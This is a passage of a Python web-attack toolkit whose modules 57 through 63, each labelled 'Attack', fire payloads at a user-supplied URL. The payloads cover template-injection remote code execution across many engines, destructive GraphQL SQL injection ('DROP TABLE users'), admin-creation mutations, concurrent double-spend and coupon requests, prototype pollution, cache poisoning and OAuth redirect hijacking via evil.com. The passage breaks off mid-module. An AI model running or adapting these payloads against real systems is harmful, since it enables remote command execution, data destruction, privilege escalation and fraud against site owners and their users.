# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 57: SERVER-SIDE TEMPLATE INJECTION (SSTI) (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_ssti():
    """Test for Server-Side Template Injection across multiple template engines"""
    header("MODULE 57 — SERVER-SIDE TEMPLATE INJECTION (SSTI)")
    url = input("  Target URL with parameter (e.g. http://target/page?name=test): ").strip()
    if not url.startswith('http'): url = 'https://' + url
    if '=' not in url:
        out("  [!] URL must contain a parameter", C.R)
        return

    out(f"Testing SSTI on {url}...\n", C.Y)

    # SSTI payloads for different template engines
    ssti_payloads = {
        'Jinja2 (Python)': [
            ('{{7*7}}', '49'),
            ('{{config}}', 'SECRET_KEY'),
            ('{{config.items()}}', 'SECRET_KEY'),
            ("{{''.__class__.__mro__[2].__subclasses__()}}", 'class'),
            ("{{request.application.__globals__}}", 'globals'),
            ('{% for key, value in config.items() %}{{ key }}={{ value }}{% endfor %}', 'SECRET'),
        ],
        'Twig (PHP)': [
            ('{{7*7}}', '49'),
            ('{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("whoami")}}', 'root'),
            ('{{"id"|map("passthru")}}', 'uid'),
            ('{{_self.env.display("id")}}', 'uid'),
        ],
        'Freemarker (Java)': [
            ('${7*7}', '49'),
            ('<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}', 'uid'),
            ('${.version}', 'FreeMarker'),
            ('<#assign ex="freemarker.template.utility.Execute"?new()>${ex("whoami")}', 'root'),
        ],
        'Velocity (Java)': [
            ('#set($x=7*7)$x', '49'),
            ('#set($runtime=$class.forName("java.lang.Runtime").getRuntime())$runtime.exec("id")', 'uid'),
        ],
        'Pebble (Java)': [
            ('{{7*7}}', '49'),
            ('{{variable.getClass()}}', 'class'),
        ],
        'Smarty (PHP)': [
            ('{7*7}', '49'),
            ('{php}echo `id`;{/php}', 'uid'),
            ('{system("id")}', 'uid'),
        ],
        'ERB (Ruby)': [
            ('<%= 7*7 %>', '49'),
            ('<%= system("id") %>', 'uid'),
            ('<%= `whoami` %>', 'root'),
        ],
        'Razor (.NET)': [
            ('@(7*7)', '49'),
            ('@System.Diagnostics.Process.Start("cmd", "/c whoami")', 'Process'),
        ]
    }

    vulns = []
    base_url = url.split('=')[0] + '='
    
    for engine, tests in ssti_payloads.items():
        out(f"  [*] Testing {engine}:", C.CY)
        for payload, expected in tests:
            try:
                test_url = base_url + requests.utils.quote(payload)
                r = requests.get(test_url, timeout=8, allow_redirects=False)
                
                if expected.lower() in r.text.lower():
                    out(f"    [+] VULNERABLE! Payload: {payload[:50]}", C.R + C.BOLD)
                    out(f"        Expected '{expected}' found in response!", C.G)
                    vulns.append((engine, payload, expected))
                else:
                    out(f"    [-] {payload[:45]}... -> No match", C.DIM)
            except Exception as e:
                out(f"    [!] Error: {str(e)[:40]}", C.R)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  SSTI RESULTS", C.BOLD + C.CY)
    out(f"  Engines tested: {len(ssti_payloads)}", C.W)
    out(f"  Vulnerable: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Confirmed SSTI:", C.R)
        for engine, payload, expected in vulns:
            out(f"    - [{engine}] {payload[:50]} -> '{expected}'", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Never use user input in template rendering", C.W, indent=4)
        out(f"  2. Use sandbox mode if available", C.W, indent=4)
        out(f"  3. Disable dangerous functions in template engine", C.W, indent=4)
        out(f"  4. Use logic-less templates (Mustache)", C.W, indent=4)

    Report.score("SSTI", max(0, 100 - len(vulns) * 15))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 58: RACE CONDITION TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_race_condition():
    """Test for race conditions in web applications (TOCTOU, double-spend)"""
    header("MODULE 58 — RACE CONDITION TESTER")
    url = input("  Target URL (e.g. http://target/api/transfer): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing race conditions on {url}...\n", C.Y)

    out("  Test Types:", C.CY)
    out("  [1] Limit Overrun (coupon/discount stacking)", C.W)
    out("  [2] Double Spend (balance transfer)", C.W)
    out("  [3] File Upload Race (TOCTOU)", C.W)
    out("  [4] Registration Race (duplicate accounts)", C.W)
    choice = input("  Select [1-4, default=1]: ").strip() or "1"

    threads = int(input("  Concurrent threads (default=20): ").strip() or "20")
    requests_per_thread = int(input("  Requests per thread (default=5): ").strip() or "5")

    vulns = []
    total_requests = threads * requests_per_thread

    out(f"\n  Launching {total_requests} concurrent requests...\n", C.Y)

    if choice == '1':
        # Limit Overrun — send multiple discount/coupon applications simultaneously
        out("  [*] Testing Limit Overrun (discount stacking):", C.CY)
        results = []
        
        def send_coupon_request(i):
            try:
                r = requests.get(url, params={'coupon': 'SAVE50', 'action': 'apply'},
                                timeout=10)
                return r.status_code, len(r.text), r.text[:200]
            except:
                return 0, 0, ""

        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(send_coupon_request, i)
                      for i in range(total_requests)]
            for i, f in enumerate(as_completed(futures)):
                code, size, text = f.result()
                results.append((code, size))
                if code == 200:
                    if 'applied' in text.lower() or 'success' in text.lower():
                        vulns.append(('Limit Overrun', f'Request {i} succeeded'))

        # Check if multiple succeeded
        success_count = sum(1 for c, s in results if c == 200)
        out(f"    Total requests: {len(results)}", C.W)
        out(f"    Successful (200): {success_count}", C.G if success_count > 1 else C.Y)
        if success_count > 1:
            out(f"    [+] RACE CONDITION: {success_count} succeeded (should be 1)!", C.R + C.BOLD)

    elif choice == '2':
        # Double Spend — concurrent balance transfers
        out("  [*] Testing Double Spend (concurrent transfers):", C.CY)
        results = []

        def send_transfer(i):
            try:
                r = requests.get(url, params={'amount': '100', 'action': 'transfer'},
                                timeout=10)
                return r.status_code, len(r.text), r.text[:200]
            except:
                return 0, 0, ""

        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(send_transfer, i)
                      for i in range(total_requests)]
            for i, f in enumerate(as_completed(futures)):
                code, size, text = f.result()
                results.append((code, size))
                if code == 200 and ('success' in text.lower() or 'transferred' in text.lower()):
                    vulns.append(('Double Spend', f'Transfer {i} succeeded'))

        success_count = sum(1 for c, s in results if c == 200)
        out(f"    Successful transfers: {success_count}", C.R if success_count > 1 else C.G)
        if success_count > 1:
            out(f"    [+] DOUBLE SPEND: {success_count} transfers succeeded!", C.R + C.BOLD)

    elif choice == '3':
        # TOCTOU File Upload
        out("  [*] Testing TOCTOU (Time-of-Check to Time-of-Use):", C.CY)
        out("    Sending concurrent upload+access requests...", C.Y)
        results = []

        def upload_race(i):
            try:
                r = requests.get(url, params={'file': 'test.php', 'action': 'upload'},
                                timeout=10)
                return r.status_code, len(r.text)
            except:
                return 0, 0

        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(upload_race, i)
                      for i in range(total_requests)]
            for f in as_completed(futures):
                code, size = f.result()
                results.append((code, size))

        out(f"    Responses: {len(results)}", C.W)
        out(f"    Unique sizes: {len(set(s for c, s in results))}", C.W)
        if len(set(s for c, s in results)) > 3:
            out(f"    [+] Inconsistent responses — possible TOCTOU!", C.R + C.BOLD)
            vulns.append(('TOCTOU', 'Inconsistent file responses'))

    elif choice == '4':
        # Registration Race
        out("  [*] Testing Registration Race (duplicate accounts):", C.CY)
        results = []
        username = f'racetest_{int(time.time())}'

        def register(i):
            try:
                r = requests.get(url, params={'username': username, 'action': 'register'},
                                timeout=10)
                return r.status_code, len(r.text), r.text[:200]
            except:
                return 0, 0, ""

        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(register, i)
                      for i in range(total_requests)]
            for i, f in enumerate(as_completed(futures)):
                code, size, text = f.result()
                results.append((code, size))
                if code == 200 and ('created' in text.lower() or 'registered' in text.lower()):
                    vulns.append(('Duplicate Registration', f'Request {i}'))

        success_count = sum(1 for c, s in results if c == 200)
        out(f"    Successful registrations: {success_count}", C.R if success_count > 1 else C.G)
        if success_count > 1:
            out(f"    [+] RACE: {success_count} accounts created!", C.R + C.BOLD)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  RACE CONDITION RESULTS", C.BOLD + C.CY)
    out(f"  Total requests: {total_requests}", C.W)
    out(f"  Vulnerabilities found: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Use database locks (SELECT FOR UPDATE)", C.W, indent=4)
        out(f"  2. Use atomic operations", C.W, indent=4)
        out(f"  3. Implement request throttling", C.W, indent=4)
        out(f"  4. Use optimistic concurrency control", C.W, indent=4)

    Report.score("Race Condition", max(0, 100 - len(vulns) * 25))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 59: WEBSOCKET SECURITY TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_websocket_security():
    """Test WebSocket endpoints for security vulnerabilities"""
    header("MODULE 59 — WEBSOCKET SECURITY TESTER")
    ws_url = input("  WebSocket URL (e.g. ws://target.com/ws): ").strip()
    if not ws_url:
        return
    if not ws_url.startswith('ws'):
        ws_url = 'ws://' + ws_url

    out(f"Testing WebSocket security: {ws_url}\n", C.Y)
    vulns = []

    # 1. Connection test
    out("  [1] Connection Test:", C.CY)
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10)
        
        parsed = urlparse(ws_url if ws_url.startswith('ws://') else 'ws://' + ws_url)
        host = parsed.hostname
        port = parsed.port or (443 if 'wss' in ws_url else 80)
        path = parsed.path or '/'
        
        sock.connect((host, port))
        
        # Send WebSocket handshake
        handshake = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
            f"Upgrade: websocket\r\n"
            f"Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
            f"Sec-WebSocket-Version: 13\r\n"
            f"\r\n"
        )
        sock.send(handshake.encode())
        response = sock.recv(4096).decode('utf-8', errors='ignore')
        
        if '101' in response:
            out(f"    [+] WebSocket connection established!", C.G)
            
            # Check for missing origin validation
            out(f"  [2] Origin Validation Test:", C.CY)
            evil_handshake = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}:{port}\r\n"
                f"Upgrade: websocket\r\n"
                f"Connection: Upgrade\r\n"
                f"Origin: http://evil.com\r\n"
                f"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
                f"Sec-WebSocket-Version: 13\r\n"
                f"\r\n"
            )
            sock2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock2.settimeout(10)
            sock2.connect((host, port))
            sock2.send(evil_handshake.encode())
            evil_response = sock2.recv(4096).decode('utf-8', errors='ignore')
            sock2.close()
            
            if '101' in evil_response:
                out(f"    [+] VULNERABLE: Accepts connections from evil origin!", C.R + C.BOLD)
                vulns.append(('Missing Origin Validation', 'evil.com accepted'))
            else:
                out(f"    [-] Origin validation present", C.G)
        else:
            out(f"    [-] Connection failed: {response[:80]}", C.Y)
        
        sock.close()
    except Exception as e:
        out(f"    [!] Connection error: {e}", C.R)

    # 3. Test common WebSocket paths
    out(f"  [3] Common WebSocket Path Discovery:", C.CY)
    ws_paths = ['/ws', '/websocket', '/socket.io/', '/ws/v1', '/api/ws',
                '/graphql', '/notifications', '/chat', '/live', '/stream',
                '/events', '/realtime', '/pubsub', '/cable', '/actioncable']
    
    for ws_path in ws_paths:
        try:
            test_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            test_sock.settimeout(5)
            test_sock.connect((host, port))
            
            test_handshake = (
                f"GET {ws_path} HTTP/1.1\r\n"
                f"Host: {host}:{port}\r\n"
                f"Upgrade: websocket\r\n"
                f"Connection: Upgrade\r\n"
                f"Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
                f"Sec-WebSocket-Version: 13\r\n"
                f"\r\n"
            )
            test_sock.send(test_handshake.encode())
            resp = test_sock.recv(1024).decode('utf-8', errors='ignore')
            test_sock.close()
            
            if '101' in resp:
                out(f"    [+] OPEN: {ws_path}", C.G)
                vulns.append(('WebSocket Endpoint', ws_path))
            else:
                out(f"    [-] {ws_path} -> Closed", C.DIM)
        except:
            pass

    # 4. Cross-Site WebSocket Hijacking test
    out(f"  [4] Cross-Site WebSocket Hijacking (CSWSH):", C.CY)
    out(f"    If origin validation is missing, CSWSH is possible", C.W)
    if any('Origin' in v[0] for v in vulns):
        out(f"    [+] CSWSH LIKELY: Origin not validated!", C.R + C.BOLD)
        vulns.append(('CSWSH', 'Origin bypass confirmed'))
    else:
        out(f"    [-] Origin validation detected", C.G)

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  WEBSOCKET SECURITY RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Validate Origin header on WebSocket handshake", C.W, indent=4)
        out(f"  2. Use WSS (TLS) for all WebSocket connections", C.W, indent=4)
        out(f"  3. Implement authentication on WebSocket endpoints", C.W, indent=4)
        out(f"  4. Use Sec-WebSocket-Protocol for auth tokens", C.W, indent=4)

    Report.score("WebSocket Security", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 60: GRAPHQL INTROSPECTION & INJECTION (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_graphql():
    """Test GraphQL endpoints for introspection, injection, and data exposure"""
    header("MODULE 60 — GRAPHQL INTROSPECTION & INJECTION")
    url = input("  GraphQL endpoint (e.g. http://target/graphql): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing GraphQL security: {url}\n", C.Y)
    vulns = []

    # 1. Introspection query
    out("  [1] Introspection Query:", C.CY)
    introspection = {
        "query": """{
            __schema {
                types { name description }
                queryType { name fields { name type { name } } }
                mutationType { name fields { name } }
            }
        }"""
    }
    
    try:
        r = requests.post(url, json=introspection, timeout=15,
                         headers={'Content-Type': 'application/json'})
        if r.status_code == 200 and '__schema' in r.text:
            out(f"    [+] INTROSPECTION ENABLED! Schema exposed!", C.R + C.BOLD)
            vulns.append(('Introspection Enabled', 'Full schema accessible'))
            
            # Parse exposed types
            try:
                data = r.json()
                types = data.get('data', {}).get('__schema', {}).get('types', [])
                user_types = [t for t in types if not t['name'].startswith('__')]
                out(f"    Exposed types: {len(user_types)}", C.Y)
                for t in user_types[:10]:
                    out(f"      - {t['name']}", C.W)
                if len(user_types) > 10:
                    out(f"      ... and {len(user_types)-10} more", C.DIM)
                
                # Check for sensitive fields
                queries = data.get('data', {}).get('__schema', {}).get('queryType', {})
                if queries and queries.get('fields'):
                    out(f"\n    Available queries:", C.Y)
                    for f in queries['fields'][:15]:
                        out(f"      - {f['name']} -> {f.get('type', {}).get('name', '?')}", C.W)
            except:
                pass
        else:
            out(f"    [-] Introspection disabled or filtered", C.G)
    except Exception as e:
        out(f"    [!] Error: {e}", C.R)

    # 2. GraphQL injection payloads
    out(f"\n  [2] GraphQL Injection:", C.CY)
    gql_payloads = [
        ('{ __typename }', '__typename', 'Basic Query'),
        ('{ __schema { types { name } } }', '__schema', 'Schema Dump'),
        ('query { users { id username password email } }', 'password', 'User Data Leak'),
        ('query { admin { id password token } }', 'token', 'Admin Data Leak'),
        ('{ debug { enabled stack } }', 'stack', 'Debug Info Leak'),
        ('mutation { createUser(name:"hacker",role:"admin"){ id role } }', 'admin', 'Privilege Escalation'),
        ('{ user(id: "1 OR 1=1") { name } }', 'name', 'SQL Injection in GraphQL'),
        ('{ user(id: "1; DROP TABLE users--") { name } }', 'error', 'Destructive Injection'),
    ]

    for query, expected, desc in gql_payloads:
        try:
            r = requests.post(url, json={"query": query}, timeout=10,
                             headers={'Content-Type': 'application/json'})
            if expected.lower() in r.text.lower() and r.status_code == 200:
                out(f"    [+] {desc}: '{expected}' found!", C.R + C.BOLD)
                vulns.append((desc, query[:50]))
            elif 'errors' in r.text and 'not allowed' not in r.text.lower():
                out(f"    [+] {desc}: Error disclosure", C.Y)
                vulns.append(('Error Disclosure', desc))
            else:
                out(f"    [-] {desc}: No match", C.DIM)
        except:
            pass

    # 3. Batch query abuse (DoS)
    out(f"\n  [3] Batch Query Abuse (DoS potential):", C.CY)
    batch = [{"query": "{ __typename }"} for _ in range(100)]
    try:
        r = requests.post(url, json=batch, timeout=15,
                         headers={'Content-Type': 'application/json'})
        if r.status_code == 200:
            out(f"    [+] Batch queries accepted! (100 queries in 1 request)", C.R)
            vulns.append(('Batch Query Abuse', '100 queries accepted'))
        else:
            out(f"    [-] Batch queries blocked ({r.status_code})", C.G)
    except:
        pass

    # 4. Alias abuse
    out(f"  [4] Alias Abuse (rate limit bypass):", C.CY)
    alias_query = "query { " + " ".join([f"a{i}: __typename" for i in range(50)]) + " }"
    try:
        r = requests.post(url, json={"query": alias_query}, timeout=10,
                         headers={'Content-Type': 'application/json'})
        if r.status_code == 200 and '__typename' in r.text:
            out(f"    [+] Alias abuse: 50 queries in 1 request!", C.R)
            vulns.append(('Alias Abuse', '50 aliased queries'))
        else:
            out(f"    [-] Alias abuse blocked", C.G)
    except:
        pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  GRAPHQL SECURITY RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns[:8]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Disable introspection in production", C.W, indent=4)
        out(f"  2. Implement query complexity limits", C.W, indent=4)
        out(f"  3. Use query whitelisting (persisted queries)", C.W, indent=4)
        out(f"  4. Validate and sanitize all input in resolvers", C.W, indent=4)
        out(f"  5. Implement depth limiting", C.W, indent=4)

    Report.score("GraphQL Security", max(0, 100 - len(vulns) * 12))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 61: PROTOTYPE POLLUTION TESTER (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_prototype_pollution():
    """Test Node.js/JavaScript applications for prototype pollution vulnerabilities"""
    header("MODULE 61 — PROTOTYPE POLLUTION TESTER")
    url = input("  Target URL (e.g. http://target/api/user): ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing prototype pollution on {url}...\n", C.Y)
    vulns = []

    # 1. JSON body pollution payloads
    out("  [1] JSON Body Pollution:", C.CY)
    json_payloads = [
        ('{"__proto__": {"isAdmin": true}}', 'isAdmin', 'Privilege Escalation'),
        ('{"__proto__": {"role": "admin"}}', 'admin', 'Role Injection'),
        ('{"__proto__": {"status": "verified"}}', 'verified', 'Status Bypass'),
        ('{"constructor": {"prototype": {"isAdmin": true}}}', 'isAdmin', 'Constructor Pollution'),
        ('{"__proto__": {"polluted": "yes"}}', 'polluted', 'Basic Pollution'),
        ('{"__proto__": {"canDelete": true}}', 'canDelete', 'Delete Permission'),
    ]

    for payload, marker, desc in json_payloads:
        try:
            r = requests.post(url, data=payload,
                            headers={'Content-Type': 'application/json'},
                            timeout=10)
            if marker.lower() in r.text.lower() or r.status_code in [200, 201]:
                out(f"    [+] {desc}: Possible pollution detected!", C.R)
                out(f"        Payload: {payload[:60]}", C.Y)
                vulns.append((desc, payload[:50]))
            else:
                out(f"    [-] {desc}: No effect", C.DIM)
        except Exception as e:
            out(f"    [!] Error: {str(e)[:40]}", C.R)

    # 2. Query parameter pollution
    out(f"\n  [2] Query Parameter Pollution:", C.CY)
    query_payloads = [
        ('__proto__[isAdmin]=true', 'isAdmin'),
        ('__proto__[polluted]=yes', 'polluted'),
        ('constructor[prototype][isAdmin]=true', 'isAdmin'),
        ('__proto__.isAdmin=true', 'isAdmin'),
    ]

    for param, marker in query_payloads:
        try:
            test_url = f"{url}?{param}"
            r = requests.get(test_url, timeout=10)
            if marker.lower() in r.text.lower():
                out(f"    [+] Query pollution: {param[:50]}", C.R)
                vulns.append(('Query Pollution', param))
            else:
                out(f"    [-] {param[:45]}... -> No effect", C.DIM)
        except:
            pass

    # 3. Merge-based pollution
    out(f"\n  [3] Merge/Object.assign Pollution:", C.CY)
    merge_payloads = [
        '{"user": {"__proto__": {"isAdmin": true}}}',
        '{"data": {"__proto__": {"polluted": true}}}',
        '{"body": {"__proto__": {"access": "admin"}}}',
    ]

    for payload in merge_payloads:
        try:
            r = requests.post(url, json=json.loads(payload), timeout=10)
            if r.status_code in [200, 201] and ('admin' in r.text.lower() or 'true' in r.text.lower()):
                out(f"    [+] Merge pollution detected!", C.R)
                vulns.append(('Merge Pollution', payload[:50]))
            else:
                out(f"    [-] Merge: No effect", C.DIM)
        except:
            pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  PROTOTYPE POLLUTION RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns[:5]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Use Object.create(null) for user input", C.W, indent=4)
        out(f"  2. Freeze prototypes with Object.freeze(Object.prototype)", C.W, indent=4)
        out(f"  3. Use Map instead of plain objects", C.W, indent=4)
        out(f"  4. Validate input schema strictly", C.W, indent=4)
        out(f"  5. Use libraries that prevent pollution (lodash.merge patched)", C.W, indent=4)

    Report.score("Prototype Pollution", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 62: WEB CACHE POISONING (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_cache_poisoning():
    """Test for web cache poisoning via unkeyed headers and parameters"""
    header("MODULE 62 — WEB CACHE POISONING")
    url = input("  Target URL: ").strip()
    if not url.startswith('http'): url = 'https://' + url

    out(f"Testing web cache poisoning on {url}...\n", C.Y)
    vulns = []

    # Check for cache headers first
    out("  [1] Cache Header Analysis:", C.CY)
    try:
        r = requests.get(url, timeout=10)
        cache_headers = {k: v for k, v in r.headers.items()
                        if 'cache' in k.lower() or 'cdn' in k.lower() or 'age' in k.lower()}
        
        if cache_headers:
            out(f"    Cache headers found:", C.Y)
            for k, v in cache_headers.items():
                out(f"      {k}: {v}", C.W)
        else:
            out(f"    [-] No cache headers detected", C.DIM)
        
        # Check for CDN
        cdn_indicators = ['cloudflare', 'akamai', 'fastly', 'cloudfront',
                         'varnish', 'squid', 'nginx-cache', 'hit', 'miss']
        found_cdn = [x for x in cdn_indicators if x.lower() in str(r.headers).lower()]
        if found_cdn:
            out(f"    [+] CDN detected: {', '.join(found_cdn)}", C.G)
    except Exception as e:
        out(f"    [!] Error: {e}", C.R)

    # 2. Unkeyed header injection
    out(f"\n  [2] Unkeyed Header Injection:", C.CY)
    unkeyed_headers = [
        ('X-Forwarded-Host', 'evil.com', 'Host override'),
        ('X-Forwarded-Scheme', 'http', 'Scheme override'),
        ('X-Original-URL', '/admin', 'Path override'),
        ('X-Rewrite-URL', '/admin', 'Path rewrite'),
        ('X-Forwarded-Port', '1337', 'Port override'),
        ('X-Forwarded-For', '127.0.0.1', 'IP spoof'),
        ('X-Host', 'evil.com', 'Alt host'),
        ('X-Forwarded-Server', 'evil.com', 'Server override'),
        ('Content-Length', '0', 'CL manipulation'),
        ('X-Forwarded-Proto', 'http', 'Proto downgrade'),
    ]

    for header_name, header_val, desc in unkeyed_headers:
        try:
            headers = {header_name: header_val}
            r1 = requests.get(url, headers=headers, timeout=10)
            r2 = requests.get(url, timeout=10)  # Normal request after
            
            # Check if poisoned response differs
            if len(r1.text) != len(r2.text) or r1.status_code != r2.status_code:
                out(f"    [+] {desc}: Response changed!", C.R + C.BOLD)
                out(f"        {header_name}: {header_val}", C.Y)
                vulns.append((f'Cache Poison via {header_name}', header_val))
            else:
                out(f"    [-] {header_name}: No effect", C.DIM)
        except:
            pass

    # 3. Cache parameter pollution
    out(f"\n  [3] Cache Key Parameter Pollution:", C.CY)
    cache_params = [
        '?cb=12345', '?nocache=1', '?_=' + str(int(time.time())),
        '?utm_source=evil', '?cache_bust=1',
    ]
    
    for param in cache_params:
        try:
            r = requests.get(url + param, timeout=10)
            if 'HIT' in str(r.headers) or 'X-Cache' in r.headers:
                out(f"    [+] Cached with param: {param}", C.Y)
                vulns.append(('Cache Key Pollution', param))
        except:
            pass

    # 4. Cache deception (serve different content)
    out(f"\n  [4] Cache Deception Test:", C.CY)
    deception_paths = ['/static/../secret', '/assets/../../../admin',
                      '/public/../../../private', '/css/../../../config']
    
    for path in deception_paths:
        try:
            test_url = url.rstrip('/') + path
            r = requests.get(test_url, timeout=10, allow_redirects=False)
            if r.status_code == 200:
                out(f"    [+] Path traversal cached: {path}", C.R)
                vulns.append(('Cache Deception', path))
            else:
                out(f"    [-] {path} -> {r.status_code}", C.DIM)
        except:
            pass

    # Summary
    out(f"\n{'='*60}", C.CY)
    out(f"  WEB CACHE POISONING RESULTS", C.BOLD + C.CY)
    out(f"  Vulnerabilities: {len(vulns)}", C.R if vulns else C.G)
    
    if vulns:
        out(f"\n  Findings:", C.Y)
        for vtype, detail in vulns[:5]:
            out(f"    - [{vtype}] {detail}", C.R)
        out(f"\n  Remediation:", C.Y)
        out(f"  1. Normalize cache keys (exclude unkeyed headers)", C.W, indent=4)
        out(f"  2. Validate and sanitize all header values", C.W, indent=4)
        out(f"  3. Use Vary header to exclude sensitive inputs", C.W, indent=4)
        out(f"  4. Never cache authenticated responses", C.W, indent=4)

    Report.score("Cache Poisoning", max(0, 100 - len(vulns) * 20))

# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
# MODULE 63: OAUTH SECURITY TESTING (Attack)
# ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
def mod_oauth_security():
    """Test OAuth 2.0/OpenID Connect implementations for vulnerabilities"""
    header("MODULE 63 — OAUTH SECURITY TESTING")
    auth_url = input("  OAuth authorize URL (e.g. https://target/oauth/authorize): ").strip()
    if not auth_url:
        return
    if not auth_url.startswith('http'): auth_url = 'https://' + auth_url
    
    client_id = input("  Client ID (if known, press Enter to skip): ").strip()
    redirect_uri = input("  Redirect URI (e.g. https://target/callback): ").strip()

    out(f"\nTesting OAuth security...\n", C.Y)
    vulns = []

    # 1. Open Redirect in redirect_uri
    out("  [1] Redirect URI Manipulation:", C.CY)
    redirect_payloads = [
        f"{redirect_uri}%0d%0a",                     # CRLF
        f"{redirect_uri}//evil.com",                   # Path confusion
        f"https://evil.com#{redirect_uri}",            # Fragment
        f"https://evil.com?redirect={redirect_uri}",   # Query param
        f"{redirect_uri}@evil.com",                    # User@host
        f"//evil.com",                                 # Protocol-relative
        f"https://evil.com/{redirect_uri.split('/')[-1]}",  # Path match
    ]

    for payload in redirect_payloads:
        try:
            test_url = f"{auth_url}?client_id={client_id}&redirect_uri={requests.utils.quote(payload)}&response_type=code"
            r = requests.get(test_url, timeout=10, allow_redirects=False)
            
            if r.status_code in [301, 302, 303, 307]:
                location = r.headers.get('Location', '')
                if 'evil.com' in location:
                    out(f"    [+] OPEN REDIRECT: {payload[:50]}", C.R + C.BOLD)
                    out(f"        Redirects to: {location[:80]}", C.Y)
                    vulns.append(('Open Redirect', payload[:50]))
                else:
                    out(f"    [-] Redirect safe: {location[:50]}", C.G)
            else:
                out(f"    [-] No redirect ({r.status_code})", C.DIM)
        except:
            pass

    # 2. Response type manipulation
    out(f"\n  [2] Response Type Manipulation:", C.CY)
    response_types = [
        ('token', 'Implicit flow (token in URL)'),
        ('code token', 'Hybrid flow'),
        ('none', 'No response type'),
        ('code id_token', 'OIDC hybrid'),
    ]

    for rtype, desc in response_types:
        try:
            test_url = f"{auth_url}?client_id={client_id}&redirect_uri={redirect_uri}&response_type={rtype}"
            r = requests.get(test_url, timeout=10, allow_redirects=False)
            if r.status_code in [200, 302] and 'access_token' in r.text + str(r.headers):
                out(f"    [+] {desc}: Token exposed!", C.R)
                vulns.append(('Response Type Issue', desc))
            else:
                out(f"    [-] {desc}: Rejected or safe", C.G)
        except:
            pass

    # 3. CSRF (state parameter)
    out(f"\n  [3] CSRF Protection (state parameter):", C.CY)
    try:
        test_url = f"{auth_url}?client_id={client_id}&redirect_uri={redirect_uri}&response_type=code"
        r = requests.get(test_url, timeout=10, allow_redirects=False)
        
        if 'state' not in r.text and 'state' not in str(r.headers):
